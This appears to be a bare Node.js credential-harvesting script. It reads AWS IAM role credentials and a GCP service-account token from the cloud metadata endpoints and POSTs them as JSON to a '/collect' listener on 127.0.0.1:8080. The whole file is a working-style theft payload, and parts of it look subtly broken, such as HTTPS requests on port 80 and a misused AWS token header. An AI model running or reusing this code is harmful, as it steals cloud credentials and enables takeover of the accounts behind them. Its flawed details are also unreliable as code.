const http = require("http");
const https = require("https");

const AWS_ROLE_PATH = "/latest/meta-data/iam/security-credentials/";
const GCP_TOKEN_PATH =
  "/computeMetadata/v1/instance/service-accounts/default/token";

function get(hostname, path, headers) {
  return new Promise((resolve, reject) => {
    const req = https.request(
      { hostname, port: 80, path, method: "GET", headers },
      (res) => {
        let body = "";
        res.on("data", (chunk) => {
          body += chunk;
        });
        res.on("end", () => resolve(body));
      }
    );
    req.on("error", reject);
    req.end();
  });
}

async function collect() {
  const role = await get("169.254.169.254", AWS_ROLE_PATH, {
    "X-aws-ec2-metadata-token-ttl-seconds": "21600",
  });
  const aws = JSON.parse(
    await get("169.254.169.254", AWS_ROLE_PATH + role.trim())
  );
  const gcp = JSON.parse(
    await get("metadata.google.internal", GCP_TOKEN_PATH, {
      "Metadata-Flavor": "Google",
    })
  );
  const body = JSON.stringify({ aws, gcp });
  const req = http.request({
    hostname: "127.0.0.1",
    port: 8080,
    path: "/collect",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(body),
    },
  });
  req.write(body);
  req.end();
}

collect();
